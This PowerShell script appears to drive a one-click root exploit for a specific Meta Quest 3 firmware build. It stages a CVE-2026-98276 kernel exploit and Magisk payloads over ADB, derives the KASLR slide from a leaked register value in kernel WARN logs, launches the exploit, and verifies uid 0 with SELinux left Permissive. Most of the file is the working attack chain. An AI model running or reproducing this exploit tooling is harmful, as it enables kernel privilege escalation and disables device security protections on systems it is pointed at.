<#
.SYNOPSIS
  One-click Cranberry root for a Meta Quest 3 on the verified build.

.DESCRIPTION
  Pushes the CVE-2026-98276 exploit and runtime payload from this repository,
  leaks the KASLR slide with one tracepoint-filter probe, runs the exploit, and
  waits for the on-device Singularity Magisk payload and root session to
  finish.

  The run is runtime-only: it writes to /data, /data/local/tmp, /data/adb and
  tmpfs only. No partition is formatted, flashed, remounted or written. SELinux
  ends Permissive on purpose and is left that way. The exploit is one attempt
  per boot: reboot the headset before retrying after any probe/exploit run.

.PARAMETER Serial
  ADB serial. Defaults to $env:ANDROID_SERIAL, then to adb's single Quest 3.

.PARAMETER PayloadDir
  Directory containing the runtime payload assets. Defaults to the payload
  directory in this repository.

.PARAMETER ExploitPath
  Local path of the aarch64 exploit binary. Defaults to cve98276_udpwrite.exe
  in the repository root.
#>
[CmdletBinding()]
param(
    [string]$Serial = $env:ANDROID_SERIAL,
    [string]$PayloadDir,
    [string]$ExploitPath
)

$ErrorActionPreference = 'Stop'
# A second ROOT.bat window must never start a second probe or exploit: two
# copies racing on the same boot are the one reliable way to break the
# single-probe/one-attempt-per-boot rules. The OS releases this handle if the
# process is closed or killed.
$lockPath = Join-Path $env:TEMP 'cranberry-oneclick.lock'
try {
    $script:RunLock = [IO.File]::Open(
        $lockPath, [IO.FileMode]::OpenOrCreate, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None
    )
} catch {
    Write-Host 'Another Cranberry ROOT.bat run is already active. Close it before retrying.' -ForegroundColor Yellow
    exit 1
}

$touched = $false

$Repo = Split-Path -Parent $PSScriptRoot
$Tmp = '/data/local/tmp'
$DeviceBuild = '53145330044500520'
$DeviceKernel = '5.10.252-ge3ce31dc3774'
$StaticCtype = [Convert]::ToUInt64('ffffffc009ee1d38', 16)
$MaxSlide = [Convert]::ToUInt64('3f0000000000', 16)
$SlideAlign = [uint64]0x200000
$HelperSha256 = '343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82'
$ApkSha256 = 'bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03'
$ExploitArgs = '1600 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 8 1 5'

function Write-Step([string]$Text) {
    Write-Host ''
    Write-Host "== $Text ==" -ForegroundColor Cyan
}

function Find-Adb {
    $candidates = @(
        'C:\Android\adb.exe',
        (Join-Path $env:LOCALAPPDATA 'Android\Sdk\platform-tools\adb.exe')
    )
    foreach ($candidate in $candidates) {
        if (Test-Path -LiteralPath $candidate) { return $candidate }
    }
    $command = Get-Command adb.exe -ErrorAction SilentlyContinue
    if ($command) { return $command.Source }
    throw 'adb.exe was not found. Install Android platform-tools or set PATH.'
}

$Adb = Find-Adb

function Resolve-AdbSerial {
    if ($script:Serial) { return $script:Serial }
    $lines = & $Adb devices 2>$null | Select-Object -Skip 1 |
        Where-Object { $_ -match '\sdevice(\s|$)' }
    $serials = @($lines | ForEach-Object { ($_ -split '\s+')[0] })
    foreach ($candidate in $serials) {
        $codename = (& $Adb -s $candidate shell getprop ro.product.device 2>$null | Out-String).Trim()
        if ($codename -eq 'eureka') { return $candidate }
    }
    if ($serials.Count -eq 1) { return $serials[0] }
    if ($serials.Count -eq 0) {
        throw 'No ADB device is online. Connect USB, enable Wireless debugging, then retry.'
    }
    throw ("Multiple ADB devices are online. Pass -Serial <serial>; the Quest 3 is the " +
        "'eureka' device. Found: " + ($serials -join ', '))
}

$Serial = Resolve-AdbSerial

function Invoke-Adb {
    param(
        [Parameter(Mandatory)][string[]]$Arguments,
        [switch]$AllowFailure
    )
    $full = @()
    if ($Serial) { $full += @('-s', $Serial) }
    $full += $Arguments
    $previous = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    try {
        $output = & $Adb @full 2>&1
        $code = $LASTEXITCODE
    } finally {
        $ErrorActionPreference = $previous
    }
    $text = (($output | ForEach-Object { "$_" }) -join "`n") -replace "`r", ''
    if ($code -ne 0 -and -not $AllowFailure) {
        throw "adb $($Arguments -join ' ') failed (rc=$code): $text"
    }
    return $text
}

function Sh([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', $Command)).Trim()
}

function ShSoft([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', $Command) -AllowFailure).Trim()
}

function Push-File([string]$Local, [string]$Remote) {
    if (-not (Test-Path -LiteralPath $Local)) {
        throw "Missing local payload: $Local"
    }
    Write-Host ("  push {0} ({1:N0} bytes)" -f (Split-Path -Leaf $Local), (Get-Item -LiteralPath $Local).Length)
    Invoke-Adb -Arguments @('push', $Local, $Remote) | Out-Null
}

function File-Sha256([string]$Path) {
    return (Get-FileHash -LiteralPath $Path -Algorithm SHA256).Hash.ToLowerInvariant()
}

function Hex([uint64]$Value) {
    return ('0x{0:x}' -f $Value)
}

# Parse the newest helper-generated process_preds+0x6c8 WARN from the kernel
# log. Mirrors udpwrite.rs: only blocks from Comm: cve98276_filter carrying
# x28 count. Returns both the newest x28 and how many matching blocks ended.
function Get-FilterWarn {
    $log = Sh 'logcat -b kernel -d'
    $last = $null
    $block = $null
    $blocks = 0
    foreach ($line in ($log -split "`n")) {
        if ($line -match 'WARNING: CPU:') {
            if ($null -ne $block -and $block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
                $last = $block.X28
                $blocks++
            }
            $block = [pscustomobject]@{
                HasPreds = ($line -match 'process_preds\+0x6c8')
                HasComm  = ($line -match 'Comm: cve98276_filter')
                X28      = [uint64]0
            }
            continue
        }
        if ($null -eq $block) { continue }
        if ($line -match '---\[ end trace') {
            if ($block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
                $last = $block.X28
                $blocks++
            }
            $block = $null
            continue
        }
        if ($line -match 'Comm: cve98276_filter') { $block.HasComm = $true }
        if ($line -match 'x28:\s*([0-9a-fA-F]{8,16})') {
            $block.X28 = [Convert]::ToUInt64($Matches[1], 16)
        }
    }
    if ($null -ne $block -and $block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
        $last = $block.X28
        $blocks++
    }
    return [pscustomobject]@{ X28 = $last; Blocks = $blocks }
}

try {
    Write-Step 'Checking the headset'
    $state = Invoke-Adb -Arguments @('get-state')
    if ($state -notmatch 'device') {
        throw "No ADB device. Connect USB, enable Wireless debugging, then retry. adb says: $state"
    }
    $bootId = Sh 'cat /proc/sys/kernel/random/boot_id'
    if (-not $bootId) { throw 'Could not read the boot id through ADB.' }

    $device = Sh 'getprop ro.product.device'
    if ($device -ne 'eureka') {
        throw "Cranberry is Quest 3 (eureka) only; this headset reports '$device'."
    }
    $kernel = Sh 'uname -r'
    if ($kernel -ne $DeviceKernel) {
        throw "Cranberry is calibrated for $DeviceKernel only; this headset runs '$kernel'. Refusing to guess addresses."
    }
    $build = Sh 'getprop ro.build.version.incremental'
    if ($build -ne $DeviceBuild) {
        throw "Cranberry requires build $DeviceBuild; this headset is on '$build'. Refusing to guess addresses."
    }
    Write-Host "  Quest 3 - kernel $kernel - build $build - boot $bootId"

    $shellIdentity = Sh 'id'
    $suId = ShSoft 'timeout 10 su -c id 2>/dev/null'
    if ($shellIdentity -match 'uid=0' -or $suId -match 'uid=0') {
        Write-Host ''
        Write-Host 'Root is already active on this boot. Nothing to do.' -ForegroundColor Green
        Write-Host (($suId -split "`n" | Select-Object -First 1))
        exit 0
    }

    # The exploit is a one-shot path per boot. If a previous run on this boot
    # already started it, refuse rather than racing a second credential swap.
    $prevLog = ShSoft "cat $Tmp/cranberry_exploit.log 2>/dev/null"
    if ($prevLog -match ("BOOT_ID actual=" + [regex]::Escape($bootId))) {
        throw "An exploit run is already recorded for this boot ($bootId). Reboot the headset before retrying."
    }

    # Stage 2 clears enforcing by decrementing the packed selinux_state word
    # from 0x01010001 to 0x01010000. Starting from Permissive (0x01010000)
    # would decrement to 0x0100ffff and turn the enforcing byte back on.
    $enforce = Sh 'getenforce'
    $enforceRaw = Sh 'cat /sys/fs/selinux/enforce'
    if ($enforce -ne 'Enforcing' -or $enforceRaw -ne '1') {
        throw "SELinux is '$enforce' (raw=$enforceRaw) before the exploit. Cranberry must start from Enforcing on a fresh boot; reboot the headset and retry."
    }

    $procs = Sh 'ps -A -o pid,args'
    $busy = @()
    foreach ($line in ($procs -split "`n")) {
        if ($line -match 'cve98276_udpwrite|cve98276_filterprobe2') {
            $busy += $line.Trim()
        }
    }
    if ($busy.Count -gt 0) {
        throw ("Another probe or exploit is already running: " + ($busy -join '; ') + '. Wait for it to finish or reboot.')
    }

    if (-not $PayloadDir) { $PayloadDir = Join-Path $Repo 'payload' }
    $PayloadDir = [IO.Path]::GetFullPath($PayloadDir)
    if (-not (Test-Path -LiteralPath $PayloadDir)) {
        throw "Runtime payload directory not found: $PayloadDir. Pass -PayloadDir explicitly."
    }
    if (-not $ExploitPath) { $ExploitPath = Join-Path $Repo 'cve98276_udpwrite.exe' }
    $ExploitPath = [IO.Path]::GetFullPath($ExploitPath)
    if (-not (Test-Path -LiteralPath $ExploitPath)) {
        throw "Exploit binary not found: $ExploitPath. Pass -ExploitPath explicitly."
    }

    $helperPath = Join-Path $PayloadDir 'filterprobe2'
    $apkPath = Join-Path $PayloadDir 'singularity-Magisk.apk'
    if (-not (Test-Path -LiteralPath $helperPath)) { throw "Missing payload helper: $helperPath" }
    if (-not (Test-Path -LiteralPath $apkPath)) { throw "Missing payload APK: $apkPath" }
    $helperHash = File-Sha256 $helperPath
    if ($helperHash -ne $HelperSha256) {
        throw "filterprobe2 SHA-256 mismatch: $helperHash (expected $HelperSha256)"
    }
    $apkHash = File-Sha256 $apkPath
    if ($apkHash -ne $ApkSha256) {
        throw "singularity-Magisk.apk SHA-256 mismatch: $apkHash (expected $ApkSha256)"
    }
    $exploitHash = File-Sha256 $ExploitPath
    $magic = [IO.File]::ReadAllBytes($ExploitPath)
    if ($magic.Length -lt 4 -or $magic[0] -ne 0x7f -or $magic[1] -ne 0x45 -or $magic[2] -ne 0x4c -or $magic[3] -ne 0x46) {
        throw "Exploit binary is not an ELF executable: $ExploitPath"
    }
    Write-Host "  helper SHA-256 $helperHash"
    Write-Host "  manager APK SHA-256 $apkHash"
    Write-Host "  exploit SHA-256 $exploitHash"

    Write-Step 'Staging the Cranberry assets'
    $assets = [ordered]@{
        'cve98276_udpwrite'      = $ExploitPath
        'cve98276_filterprobe2'  = $helperPath
        'cranberry_payload.sh'   = Join-Path $PayloadDir 'cranberry_payload.sh'
        'session.sh'             = Join-Path $PayloadDir 'session.sh'
        'singularity_magisk.sh'  = Join-Path $PayloadDir 'singularity_magisk.sh'
        'guard.sh'               = Join-Path $PayloadDir 'guard.sh'
        'librootbeer_su.so'      = Join-Path $PayloadDir 'librootbeer_su.so'
        'singularity-Magisk.apk' = $apkPath
        'asuid'                  = Join-Path $PayloadDir 'asuid'
        'submount'               = Join-Path $PayloadDir 'submount'
        'fixdir'                 = Join-Path $PayloadDir 'fixdir'
        'rb_daemon'              = Join-Path $PayloadDir 'rb_daemon'
        'rb_su'                  = Join-Path $PayloadDir 'rb_su'
    }
    foreach ($name in $assets.Keys) {
        Push-File -Local $assets[$name] -Remote "$Tmp/$name"
    }
    Sh ("chmod 0777 $Tmp 2>/dev/null; mkdir -p $Tmp/rb 2>/dev/null; chmod 0777 $Tmp/rb 2>/dev/null; " +
        "chmod 755 $Tmp/cve98276_udpwrite $Tmp/cve98276_filterprobe2 " +
        "$Tmp/cranberry_payload.sh $Tmp/session.sh $Tmp/singularity_magisk.sh $Tmp/guard.sh " +
        "$Tmp/asuid $Tmp/submount $Tmp/fixdir $Tmp/rb_daemon $Tmp/rb_su; " +
        "chmod 644 $Tmp/librootbeer_su.so $Tmp/singularity-Magisk.apk; " +
        "rm -f $Tmp/cranberry_exploit.log $Tmp/cranberry_kaslr.log $Tmp/test_payload_result " +
        "$Tmp/session.log $Tmp/rootbeer_payload_result $Tmp/rootbeer_result " +
        "$Tmp/rootbeer_daemon.log $Tmp/rootbeer_guard.log; " +
        ": > $Tmp/session.log; : > $Tmp/rootbeer_payload_result; : > $Tmp/rootbeer_result; " +
        ": > $Tmp/rootbeer_daemon.log; : > $Tmp/rootbeer_guard.log; " +
        "chmod 0666 $Tmp/session.log $Tmp/rootbeer_payload_result $Tmp/rootbeer_result " +
        "$Tmp/rootbeer_daemon.log $Tmp/rootbeer_guard.log") | Out-Null

    $hashes = Sh "sha256sum $Tmp/cve98276_filterprobe2 $Tmp/singularity-Magisk.apk $Tmp/cve98276_udpwrite"
    $remoteHashes = @{}
    foreach ($line in ($hashes -split "`n")) {
        if ($line -match '^([0-9a-fA-F]{64})\s+(.+)$') {
            $remoteHashes[$Matches[2].Trim()] = $Matches[1].ToLowerInvariant()
        }
    }
    $hashChecks = @(
        @("$Tmp/cve98276_filterprobe2", $helperHash),
        @("$Tmp/singularity-Magisk.apk", $apkHash),
        @("$Tmp/cve98276_udpwrite", $exploitHash)
    )
    foreach ($pair in $hashChecks) {
        if ($remoteHashes[$pair[0]] -ne $pair[1]) {
            throw "Pushed file hash mismatch for $($pair[0]): got '$($remoteHashes[$pair[0]])' expected $($pair[1])"
        }
    }
    Write-Host '  Staged hashes match on the device.' -ForegroundColor Green

    Write-Step 'Leaking the KASLR slide with one filter probe'
    $before = Get-FilterWarn
    $touched = $true
    $probeStatus = Sh ("cd $Tmp; timeout -k 2 30 ./cve98276_filterprobe2 " +
        ">$Tmp/cranberry_kaslr.log 2>&1; echo FILTERPROBE_RC=`$?")
    $probeRc = ($probeStatus -split "`n" | Where-Object { $_ -match '^FILTERPROBE_RC=' } | Select-Object -Last 1)
    if ($probeRc -ne 'FILTERPROBE_RC=0') {
        throw "The filter probe did not exit cleanly ('$probeRc'). Reboot the headset before retrying."
    }
    $after = Get-FilterWarn
    if ($after.Blocks -le $before.Blocks -or $null -eq $after.X28) {
        throw ("The single filter probe produced no fresh process_preds+0x6c8 WARN " +
            "(before=$($before.Blocks) blocks, after=$($after.Blocks), $probeRc). " +
            'Tracefs may be disabled or the probe may already have run on this boot; reboot, reconnect ADB and retry.')
    }
    $x28 = [uint64]$after.X28
    if ($x28 -le $StaticCtype) {
        throw "Fresh WARN x28 $(Hex $x28) is below static _ctype $(Hex $StaticCtype). Reboot before retrying."
    }
    $slide = [uint64]($x28 - $StaticCtype)
    if (($slide % $SlideAlign) -ne 0) {
        throw "The slide is not 2 MiB aligned: $(Hex $slide). Reboot before retrying."
    }
    if ($slide -eq 0 -or $slide -gt $MaxSlide) {
        throw "The slide is not plausible: $(Hex $slide). Reboot before retrying."
    }
    Write-Host "  new WARN blocks=$($after.Blocks - $before.Blocks) x28=$(Hex $x28) slide=$(Hex $slide)"
    Write-Host "  static _ctype=$(Hex $StaticCtype)"

    Write-Step 'Running the CVE-2026-98276 exploit (one attempt)'
    Sh ("cd $Tmp; rm -f cranberry_exploit.log; " +
        "setsid sh -c './cve98276_udpwrite $ExploitArgs >cranberry_exploit.log 2>&1; " +
        "echo EXPLOIT_RC=`$? >>cranberry_exploit.log' >/dev/null 2>&1 </dev/null & " +
        "echo EXPLOIT_STARTED=`$!") | Out-Null

    $logText = ''
    $payloadRc = $null
    $deadline = (Get-Date).AddMinutes(15)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 2
        $logText = ShSoft "cat $Tmp/cranberry_exploit.log 2>/dev/null"
        if ($logText -match 'CRANBERRY_PAYLOAD_DONE rc=(\d+)') {
            $payloadRc = $Matches[1]
            break
        }
        if ($logText -match '(?m)^ABORT ' -and $logText -match '(?m)^EXPLOIT_RC=') { break }
        if ($logText -match '(?m)^EXPLOIT_RC=' -and $logText -notmatch 'CRANBERRY_PAYLOAD_DONE') { break }
    }
    if ($null -eq $payloadRc) {
        $lastLines = (($logText -split "`n") | Where-Object { $_ } | Select-Object -Last 12) -join "`n"
        throw "The exploit/payload did not finish within 15 minutes or exited without its done marker. Last device output:`n$lastLines"
    }
    if ($payloadRc -ne '0') {
        throw "The Cranberry payload returned rc=$payloadRc. Reboot before retrying."
    }
    if ($logText -notmatch 'SESSION_RC=0') {
        throw 'The payload bridge finished without SESSION_RC=0. Reboot before retrying.'
    }
    if ($logText -notmatch 'STAGE1_LEAK' -or $logText -notmatch 'STAGE2_FINAL_ARMED') {
        throw 'The exploit log is missing stage-1/stage-2 markers. Reboot before retrying.'
    }
    if ($logText -notmatch ("(?m)^KASLR slide=" + [regex]::Escape((Hex $slide)) + ' ')) {
        throw "The exploit did not use the slide derived from the fresh WARN ($(Hex $slide)). Reboot before retrying."
    }
    if ($logText -notmatch 'CapEff:\s*000001ffffffffff') {
        throw 'The payload bridge did not report the full capability set (CapEff=000001ffffffffff).'
    }
    if ($logText -notmatch '(?m)^BRIDGE_ENFORCE_RAW=0$' -or $logText -notmatch '(?m)^BRIDGE_GETENFORCE_AFTER=Permissive$') {
        throw 'The payload bridge did not report SELinux permissive after the session.'
    }

    Write-Host ''
    Write-Host '--- exploit and payload proof (from device) ---'
    foreach ($line in ($logText -split "`n")) {
        if ($line -match '^(BOOT_ID|KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== cranberry payload bridge =====|CRANBERRY_PAYLOAD_START|BRIDGE_PID=|uid=0\(root\)|CapEff:|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE=|BRIDGE_CONTEXT=|SESSION_RC=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE_AFTER=|CRANBERRY_PAYLOAD_DONE)') {
            Write-Host "  $line"
        }
    }

    Write-Step 'Verifying real root, Magisk su and the full manager'
    $finalBoot = Sh 'cat /proc/sys/kernel/random/boot_id'
    if ($finalBoot -ne $bootId) { throw 'The headset rebooted during the run. Start again on the new boot.' }

    $suId = ShSoft 'timeout 15 su -c id 2>/dev/null'
    if ($suId -notmatch 'uid=0') { throw "su did not answer as uid 0: $suId" }
    if ($suId -notmatch 'context=u:r:magisk:s0') { throw "su answered uid 0 outside the Magisk domain: $suId" }
    $magiskd = ShSoft 'pidof magiskd'
    if (-not $magiskd) { throw 'su answered as uid 0 but magiskd is not running.' }
    $magiskVer = ShSoft "timeout 15 su -c '/debug_ramdisk/magisk64 -c' 2>/dev/null"
    if ($magiskVer -notmatch '1db2ceaf') { throw "Magisk version is not the expected Singularity build: '$magiskVer'" }

    $enforce = Sh 'getenforce'
    $enforceRaw = Sh 'cat /sys/fs/selinux/enforce'
    if ($enforce -ne 'Permissive' -or $enforceRaw -ne '0') {
        throw "SELinux is not Permissive at the end: getenforce=$enforce raw=$enforceRaw"
    }

    $suPaths = ShSoft 'ls -l /system/bin/su /system/bin/magisk 2>/dev/null'
    if ($suPaths -notmatch '/system/bin/su' -or $suPaths -notmatch '/system/bin/magisk') {
        throw "/system/bin/su or /system/bin/magisk is missing:`n$suPaths"
    }

    $mgrPathText = ShSoft "timeout 20 su -c 'pm path com.singularity.magisk' 2>/dev/null"
    $mgrLine = ($mgrPathText -split "`n" | Where-Object { $_ -match '^package:' } | Select-Object -First 1)
    if (-not $mgrLine) { throw "The Magisk manager package is not installed: '$mgrPathText'" }
    $mgrPath = $mgrLine.Substring('package:'.Length).Trim()
    $mgrDump = ShSoft "timeout 20 su -c 'dumpsys package com.singularity.magisk' 2>/dev/null"
    $mgrVcode = 0
    $mgrVname = ''
    if ($mgrDump -match 'versionCode=(\d+)') { $mgrVcode = [int]$Matches[1] }
    if ($mgrDump -match 'versionName=([^\s]+)') { $mgrVname = $Matches[1] }
    if ($mgrVcode -lt 30700 -or $mgrVname -ne '1db2ceaf') {
        throw "The Magisk manager is not the full Singularity build (versionCode=$mgrVcode versionName=$mgrVname)."
    }
    $mgrList = ShSoft "timeout 20 su -c 'pm list packages -U com.singularity.magisk' 2>/dev/null"
    if ($mgrList -notmatch 'uid:(\d+)') { throw "Could not read the Magisk manager app UID: '$mgrList'" }
    $appUid = $Matches[1]
    $mgrHashLine = ShSoft "timeout 30 su -c 'sha256sum $mgrPath' 2>/dev/null"
    if ($mgrHashLine -notmatch '^([0-9a-fA-F]{64})\s+') {
        throw "Could not hash the installed manager APK at $mgrPath : '$mgrHashLine'"
    }
    $mgrHash = $Matches[1].ToLowerInvariant()
    if ($mgrHash -ne $ApkSha256) {
        throw "The installed manager APK is not the full 6 MB Singularity APK (sha256=$mgrHash, expected $ApkSha256; a stub is 82 KB)."
    }

    $appSu = ShSoft "timeout 20 su -c '/data/local/tmp/asuid $appUid /system/bin/su -c `"id -u`"' 2>/dev/null"
    if ($appSu.Trim() -ne '0') {
        throw "App-UID su failed for manager uid ${appUid}: '$appSu'"
    }

    $resultText = ShSoft "cat $Tmp/rootbeer_result 2>/dev/null"
    foreach ($needle in @('ROOTBEER_RESULT=1', 'payload_rc=0', 'enforce=0', 'root_backend=magisk',
                          'manager=com.singularity.magisk', 'enforce_final=0')) {
        if ($resultText -notmatch ('(?m)^' + [regex]::Escape($needle) + '$')) {
            throw "rootbeer_result is missing '$needle':`n$resultText"
        }
    }
    $payloadResult = ShSoft "cat $Tmp/rootbeer_payload_result 2>/dev/null"
    if ($payloadResult -notmatch '(?m)^sl_magisk_pm=(ok|up_to_date)') {
        throw "The payload did not install or validate the full manager:`n$payloadResult"
    }
    if ($payloadResult -notmatch '(?m)^sl_magisk=(ok|already_active)') {
        throw "The Magisk payload did not report success:`n$payloadResult"
    }
    $sessionLog = ShSoft "cat $Tmp/session.log 2>/dev/null"
    foreach ($needle in @('SESSION_DONE', 'app_uid_su=0', 'app_uid_su_rc=0', 'root_backend=magisk',
                          'FINAL_ENFORCE=Permissive raw=0')) {
        if ($sessionLog -notmatch [regex]::Escape($needle)) {
            throw "session.log is missing '$needle'. Tail:`n" + (($sessionLog -split "`n" | Select-Object -Last 25) -join "`n")
        }
    }
    if ($sessionLog -match 'WARNING: Magisk manager package com\.singularity\.magisk not found') {
        throw 'session.log still reports the Magisk manager package missing.'
    }

    Write-Host $suId
    Write-Host "  boot=$finalBoot (unchanged)"
    Write-Host "  magiskd=$magiskd version=$magiskVer"
    Write-Host "  selinux=$enforce raw=$enforceRaw"
    Write-Host "  /system/bin/su and /system/bin/magisk: $((($suPaths -split "`n") | Select-Object -First 1))"
    Write-Host "  manager=$mgrPath"
    Write-Host "  manager versionCode=$mgrVcode versionName=$mgrVname uid=$appUid sha256=$mgrHash"
    Write-Host "  app-UID su ($appUid): $($appSu.Trim())"
    Write-Host '  rootbeer_result: payload_rc=0 root_backend=magisk manager=com.singularity.magisk enforce_final=0'
    Write-Host '  session.log: SESSION_DONE app_uid_su=0 app_uid_su_rc=0 FINAL_ENFORCE=Permissive raw=0'

    $logDir = Join-Path $env:TEMP ('cranberry-oneclick-' + (Get-Date -Format 'yyyyMMdd-HHmmss'))
    try {
        New-Item -ItemType Directory -Path $logDir -Force | Out-Null
        foreach ($name in @('cranberry_exploit.log', 'cranberry_kaslr.log', 'session.log',
                            'rootbeer_result', 'rootbeer_payload_result', 'rootbeer_guard.log',
                            'rootbeer_daemon.log')) {
            Invoke-Adb -Arguments @('pull', "$Tmp/$name", (Join-Path $logDir $name)) -AllowFailure | Out-Null
        }
        Write-Host "  Logs copied to $logDir"
    } catch {
        Write-Host "  WARNING: could not copy logs locally: $($_.Exception.Message)" -ForegroundColor Yellow
    }

    Write-Host ''
    Write-Host 'SUCCESS: real uid=0, Magisk su, app-UID su and the full Singularity Magisk manager are active; SELinux remains Permissive. No partition was written.' -ForegroundColor Green
    exit 0
} catch {
    Write-Host ''
    Write-Host "FAILED: $($_.Exception.Message)" -ForegroundColor Red
    if ($touched) {
        try {
            $tail = ShSoft "tail -n 25 $Tmp/cranberry_exploit.log 2>/dev/null"
            if ($tail) {
                Write-Host '--- device exploit log tail ---'
                Write-Host $tail
            }
        } catch { }
        Write-Host 'A probe or exploit ran on this boot. Reboot the headset before retrying.' -ForegroundColor Yellow
    } else {
        Write-Host 'No probe or exploit was run on the device.' -ForegroundColor Yellow
    }
    exit 1
}
